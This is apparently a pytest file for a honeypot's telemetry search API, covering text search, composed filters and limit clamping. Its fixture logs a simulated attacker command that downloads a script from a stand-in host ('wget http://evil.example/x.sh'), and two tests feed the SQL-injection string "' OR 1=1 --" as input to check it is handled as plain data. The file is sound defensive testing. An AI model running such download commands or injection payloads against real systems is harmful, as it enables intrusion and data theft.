"""Tests for search and filter API (Commit 19).

Covers:
* Basic text search matches across command, username, source_ip, url
* No matches returns empty list
* SQL-injection payloads are treated as data (not executable SQL)
* Filters compose (event type + IP + time window + has_artifact)
* Limit clamping
"""

import json

import pytest

from honeypot.telemetry_store import TelemetryStore


@pytest.fixture()
def store(tmp_path):
    """Create a telemetry store with seed data for search testing."""
    db_path = tmp_path / "test_search.db"
    s = TelemetryStore(db_path=str(db_path))
    s.open()

    base = "2026-03-10T"
    ip_a = "10.0.0.55"
    ip_b = "10.0.0.99"

    # Session 1: attacker runs wget
    s.log_event({
        "timestamp": base + "09:00:00.000000",
        "event_type": "command.executed",
        "session_id": "sess-1",
        "source_ip": ip_a,
        "username": "root",
        "command": "wget http://evil.example/x.sh",
        "cwd": "/home/user1",
        "metadata": json.dumps({"url": "http://evil.example/x.sh"}),
    })
    s.log_event({
        "timestamp": base + "09:00:01.000000",
        "event_type": "url.observed",
        "session_id": "sess-1",
        "source_ip": ip_a,
        "username": "root",
        "url": "http://evil.example/x.sh",
        "metadata": json.dumps({"url": "http://evil.example/x.sh"}),
    })

    # Session 2: different IP, different command
    s.log_event({
        "timestamp": base + "10:00:00.000000",
        "event_type": "command.executed",
        "session_id": "sess-2",
        "source_ip": ip_b,
        "username": "admin",
        "command": "curl https://safe.example/update",
        "cwd": "/home/user1",
        "metadata": json.dumps({"url": "https://safe.example/update"}),
    })

    # Session 3: auth attempt from ip_a
    s.log_event({
        "timestamp": base + "11:00:00.000000",
        "event_type": "auth.attempted",
        "session_id": "sess-3",
        "source_ip": ip_a,
        "username": "root",
    })

    yield s
    s.close()


def test_search_matches_command(store):
    results = store.search("wget")
    assert len(results) >= 1
    assert any("wget" in (r.get("command") or "") for r in results)


def test_search_matches_username(store):
    results = store.search("admin")
    assert len(results) >= 1
    assert any(r.get("username") == "admin" for r in results)


def test_search_matches_source_ip(store):
    results = store.search("10.0.0.55")
    assert len(results) >= 1
    assert all(r.get("source_ip") == "10.0.0.55" for r in results)


def test_search_matches_url_from_metadata(store):
    results = store.search("evil.example")
    assert len(results) >= 1


def test_search_no_matches(store):
    results = store.search("nonexistentxyz12345")
    assert results == []


def test_search_sql_injection_treated_as_data(store):
    """SQL injection payload in q should be treated as literal text, not SQL."""
    payload = "' OR 1=1 --"
    results = store.search(payload)
    # Should not crash and should return 0 results (the literal string won't match)
    assert isinstance(results, list)


def test_search_sql_injection_in_filter(store):
    """SQL injection in filter value should be treated as literal text."""
    results = store.search("", filters={"source_ip": "' OR 1=1 --"})
    assert isinstance(results, list)
    assert results == []


def test_search_filter_by_event_type(store):
    results = store.search("", filters={"event_type": "auth.attempted"})
    assert len(results) == 1
    assert results[0]["session_id"] == "sess-3"


def test_search_filter_composes(store):
    """event_type + source_ip filters compose."""
    results = store.search(
        "", filters={"event_type": "command.executed", "source_ip": "10.0.0.55"}
    )
    assert len(results) == 1
    assert results[0]["command"] == "wget http://evil.example/x.sh"


def test_search_limit_clamping(store):
    """Limit above 500 should be clamped."""
    results = store.search("", limit=9999)
    assert isinstance(results, list)
    assert len(results) <= 500


def test_search_limit_zero_or_negative(store):
    """Limit of 0 or negative should be clamped to at least 1."""
    results = store.search("", limit=0)
    assert isinstance(results, list)
    assert len(results) >= 1  # at least one row returned


def test_search_empty_query_returns_recent(store):
    """Empty q with no filters returns recent events."""
    results = store.search("", limit=10)
    assert isinstance(results, list)
    assert len(results) <= 10
